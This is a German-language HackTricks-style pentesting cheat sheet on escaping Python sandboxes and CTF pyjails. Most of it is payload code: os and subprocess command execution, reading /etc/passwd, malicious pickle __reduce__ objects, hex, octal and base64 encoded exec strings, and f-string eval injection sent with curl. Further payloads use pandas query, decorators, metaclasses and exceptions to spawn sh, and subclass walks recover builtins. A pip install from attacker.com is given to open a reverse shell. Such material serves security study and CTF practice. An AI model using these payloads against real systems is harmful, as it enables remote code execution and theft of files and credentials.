# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Python-Sandbox umgehen

{{#include ../../../banners/hacktricks-training.md}}

Hier sind einige Tricks, um Python-Sandbox-Schutzmaßnahmen zu umgehen und beliebige Befehle auszuführen.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>Bibliotheken zur Befehlsausführung

Zuerst musst du wissen, ob du Code direkt mit einer bereits importierten Bibliothek ausführen kannst oder ob du eine dieser Bibliotheken importieren kannst:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Denk daran, dass die Funktionen _**open**_ und _**read**_ nützlich sein können, um **Dateien** innerhalb der Python-Sandbox zu lesen und **Code zu schreiben** den du **ausführen** kannst, um die Sandbox zu **umgehen** .

> [!CAUTION] > Mit der Funktion **Python2 input()** kann Python-Code ausgeführt werden, bevor das Programm abstürzt.

Python versucht, **Bibliotheken zuerst aus dem aktuellen Verzeichnis zu laden** (der folgende Befehl gibt aus, von wo Python Module lädt): `python3 -c 'import sys; print(sys.path)'`

![Python-Sandbox umgehen – Bibliotheken zur Befehlsausführung: Python versucht, Bibliotheken zuerst aus dem aktuellen Verzeichnis zu laden (der folgende Befehl gibt aus, von wo Python Module lädt ...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>Pickle-Sandbox mit den standardmäßig installierten Python-Paketen umgehen

### <span class="translation-source-anchor" id="default-packages"></span>Standardpakete

Hier findest du eine **Liste der vorinstallierten** Pakete: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Beachte, dass du über ein Pickle die Python-Umgebung dazu bringen kannst, beliebige, auf dem System installierte **Bibliotheken zu importieren** .\
Das folgende Pickle importiert beispielsweise beim Laden die Bibliothek pip, um sie zu verwenden:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

Weitere Informationen zur Funktionsweise von Pickle findest du hier: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Pip-Paket

Trick geteilt von **@isHaacK**

Wenn du Zugriff auf `pip` oder `pip.main()` hast, kannst du ein beliebiges Paket installieren und eine Reverse-Shell aufrufen:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Das Paket zum Erstellen der Reverse-Shell kannst du hier herunterladen. Beachte bitte, dass du es vor der Verwendung **entpacken, die Datei `setup.py` ändern und deine IP-Adresse für die Reverse-Shell eintragen solltest**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Dieses Paket heißt `Reverse`. Es wurde jedoch speziell so erstellt, dass nach dem Beenden der Reverse-Shell der Rest der Installation fehlschlägt. Dadurch **wird kein zusätzliches Python-Paket auf dem Server installiert** , wenn du die Verbindung beendest.

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Python-Ausdrucksauswertungs-Prüfung

Wenn eine Eingabe offenbar als Python-Ausdruck ausgewertet wird, kann ein harmloser Aufruf von `str()` dabei helfen zu bestätigen, dass das Ergebnis ausgeführt und nicht unverändert zurückgegeben wird. Passe die umgebenden Anführungszeichen an den Injektionskontext an:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Betrachte diese Prüfung allein nicht als Beweis dafür, dass beliebige Anweisungen oder Betriebssystembefehle ausgeführt werden können; die betreffende Stelle unterstützt möglicherweise nur eine eingeschränkte Ausdruckssprache.

Verwandte Web-Einstiegspunkte: [serverseitige Template-Injection](../../../pentesting-web/ssti-server-side-template-injection/README.md) und [Deserialisierung](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Python-Code auswerten

> [!WARNING]
> Beachte, dass exec mehrzeilige Zeichenfolgen und „;“ zulässt, eval jedoch nicht (siehe Walrus-Operator).

Wenn bestimmte Zeichen verboten sind, kannst du die **Hex-/Oktal-/B64** -Darstellung verwenden, um die Einschränkung zu **umgehen** :

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>F-string-Auswertungssinks

Ein anderer, aber sehr häufiger Fehler besteht darin, **vom Angreifer kontrollierte Daten in eine Zeichenfolge einzufügen und diese Zeichenfolge anschließend als F-String auszuwerten**. Das ist **keine** Jinja-/SSTI-Schwachstelle; der Python-Interpreter selbst führt alles aus, was während des zweiten Auswertungsschritts in `{...}` steht:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Wenn also geschweifte Klammern, Anführungszeichen, Punkte, Unterstriche und Klammern zulässig sind, führt eine Payload wie die folgende normalerweise zur Ausführung von Befehlen:

```python
{__import__("os").popen("id").read()}
```

Wenn Leerzeichen oder Shell-Metazeichen herausgefiltert werden, verpacke den Befehl in Base64 und dekodiere ihn innerhalb des Ausdrucks:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

Nützliche Suchmuster:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Code, der mit Benutzerdaten ein Template erstellt und anschließend `eval`, `exec` oder `compile` auf die neu zusammengesetzte Zeichenfolge anwendet
- XML-/JSON-Handler, die Zeichen mithilfe regulärer Ausdrücke prüfen, aber `{}` und Anführungszeichen weiterhin zulassen

Wenn sich der Sink hinter einem Flask-Endpunkt befindet, der rohes XML/Bytes aus `request.data` verarbeitet, beachte, dass `curl -d` standardmäßig `application/x-www-form-urlencoded` verwendet, wodurch `request.data` leer bleiben kann. Verwende stattdessen einen **Nicht-Formular** -Content-Type:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Weitere Bibliotheken, mit denen sich Python-Code auswerten lässt

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

Siehe auch einen praxisnahen Ausbruch aus einer Sandbox in PDF-Generatoren:

- ReportLab/xhtml2pdf-Auswertung von Ausdrücken in dreifachen eckigen Klammern [[[...]]] → RCE (CVE-2023-33733). Dabei wird rl_safe_eval missbraucht, um von ausgewerteten Attributen (zum Beispiel der Schriftfarbe) aus auf function.__globals__ und os.system zuzugreifen und einen gültigen Wert zurückzugeben, damit das Rendern stabil bleibt.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>Operatoren und kurze Tricks

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>Strukturelles Pattern Matching als impliziter Attributzugriff

In Python 3.10+ prüft ein Klassenmuster zunächst `isinstance(subject, Class)`. Bei einem Positionsmuster ordnet Python die Positionen über `Class.__match_args__` zu und liest diese Attribute intern aus dem Objekt aus.<sup>[[18]](#references)</sup>

Ein AST-Filter, der nur `ast.Attribute`-Zugriffe oder `getattr()`-Aufrufe zurückweist, kann diesen `ast.MatchClass`-Pfad übersehen. Dazu müssen `match/case` zulässig sein und eine passende Klasse vorhanden sein, deren `__match_args__` geändert werden kann; es handelt sich nicht um eine Umgehung, wenn das untersuchte Objekt von einem Proxy umhüllt wird, der dieselbe Einschränkung durchsetzt.<sup>[[17]](#references)</sup>

So kann beispielsweise `namedtuple()` eine veränderbare Klasse bereitstellen, selbst wenn die verfügbaren Built-ins kein `__build_class__` enthalten. Wenn wörtliche Dunder-Zeichenfolgen herausgefiltert werden, setze den Namen zur Laufzeit zusammen. Das folgende Muster ruft `__reduce_ex__` ab, ohne es über die eingereichte Attributsyntax auszulesen; in der beschriebenen Sandbox ergab Protokoll 4 die echte Python-Funktion `copyreg.__newobj__` als erstes Element der Rekonstruktionsanweisung.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

Ein zweites Klassenmuster muss mit dieser echten Funktion übereinstimmen, bevor es `__globals__` auslesen kann. Der gemeldete Ersatz für `_safe_type()` gab einen **veränderlichen Funktions-Typ-Proxy** für `type(lambda: None)` zurück, der dennoch die Instanzprüfung für Funktionen bestand. Nur durch dieses unsichere Proxy-Verhalten kann die folgende Fortsetzung das ursprüngliche Wörterbuch `__builtins__` und seinen Eintrag `__import__` offenlegen; der echte unveränderliche Funktionstyp lässt sich auf diese Weise nicht ändern. Siehe [Wiederherstellung von builtins](#builtins) für nachfolgende Primitiven zum Importieren und Ausführen von Befehlen.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>Schutzmaßnahmen durch Kodierungen umgehen (UTF-7)

In [**diesem Write-up**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy) wird UFT-7 verwendet, um beliebigen Python-Code innerhalb einer scheinbaren Sandbox zu laden und auszuführen:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

Es ist auch möglich, die Schutzmaßnahme mit anderen Kodierungen zu umgehen, z. B. mit `raw_unicode_escape` und `unicode_escape`.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>Python-Ausführung ohne Aufrufe

Wenn du dich in einer Python-Jail befindest, die **keine Aufrufe zulässt**, gibt es dennoch Möglichkeiten, **beliebige Funktionen und Code** sowie **Befehle** auszuführen.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>RCE mit [Dekoratoren](https://docs.python.org/3/glossary.html#term-decorator)

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>RCE durch Erstellen von Objekten und Überladen

Wenn du eine Klasse **deklarieren** und ein Objekt dieser Klasse **erstellen** kannst, könntest du verschiedene Methoden **schreiben/überschreiben** , die **ausgelöst** werden können, **ohne** dass du sie direkt **aufrufen musst**.

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>RCE mit benutzerdefinierten Klassen

Du kannst einige **Klassenmethoden** ändern (_indem du vorhandene Klassenmethoden überschreibst oder eine neue Klasse erstellst_), damit sie **beliebigen Code ausführen** , wenn sie **ausgelöst** werden, ohne sie direkt aufzurufen.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>Objekte mit [Metaklassen](https://docs.python.org/3/reference/datamodel.html#metaclasses) erstellen

Das Wichtigste, was Metaklassen ermöglichen, ist, **eine Instanz einer Klasse zu erstellen, ohne direkt den Konstruktor aufzurufen** , indem eine neue Klasse mit der Zielklasse als Metaklasse erstellt wird.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>Objekte mit Ausnahmen erstellen

Wenn eine **Ausnahme ausgelöst wird** , wird ein Objekt der **Exception** -Klasse **erstellt** , ohne dass du den Konstruktor direkt aufrufen musst (ein Trick von [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>Weitere RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>Datei mit builtins help & license lesen

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>Integrierte Funktionen

- [**Builtins-Funktionen von Python 2**](https://docs.python.org/2/library/functions.html)
- [**Builtins-Funktionen von Python 3**](https://docs.python.org/3/library/functions.html)

Wenn Sie auf das **`__builtins__`** -Objekt zugreifen können, können Sie Bibliotheken importieren (beachten Sie, dass Sie hier auch eine andere Stringdarstellung aus dem letzten Abschnitt verwenden könnten):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Keine Builtins

Wenn Sie kein `__builtins__` haben, können Sie nichts importieren und auch keine Dateien lesen oder schreiben, da **alle globalen Funktionen** (wie `open`, `import`, `print` ...) **nicht geladen sind**.\
Allerdings importiert Python **standardmäßig viele Module in den Speicher**. Diese Module mögen harmlos erscheinen, aber einige von ihnen **importieren auch gefährliche** Funktionen, die sich für die Ausführung von **beliebigem Code** nutzen lassen.<sup>[[4]](#references)[[5]](#references)</sup>

In den folgenden Beispielen sehen Sie, wie sich einige dieser geladenen „**harmlosen**“ Module **missbrauchen** lassen, um auf darin enthaltene **gefährliche** **Funktionen** **zuzugreifen** .

**Python 2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### <span class="translation-source-anchor" id="python3"></span>Python 3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Unten finden Sie eine umfangreichere Funktion**](#recursive-search-of-builtins-globals), um Dutzende oder **Hunderte** von **Stellen** zu finden, an denen sich die **Builtins** finden lassen.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python 2 und Python 3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### Builtins-Payloads

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>Globals und Locals

Die **`globals`** und **`locals`** zu überprüfen, ist eine gute Möglichkeit herauszufinden, worauf Sie zugreifen können.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Unten finden Sie eine umfangreichere Funktion**](#recursive-search-of-builtins-globals), um Dutzende oder **Hunderte** von **Stellen** zu finden, an denen sich die **Globals** finden lassen.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>Beliebige Codeausführung entdecken

Hier möchte ich erklären, wie sich auf einfache Weise **weitere geladene gefährliche Funktionen entdecken** lassen, und zuverlässigere Exploits vorstellen.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>Auf Unterklassen mit Umgehungen zugreifen

Einer der heikelsten Aspekte dieser Technik ist der mögliche **Zugriff auf die Basisklassen-Unterklassen**. In den vorherigen Beispielen geschah dies mit `''.__class__.__base__.__subclasses__()`, aber es gibt **auch andere Möglichkeiten**:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
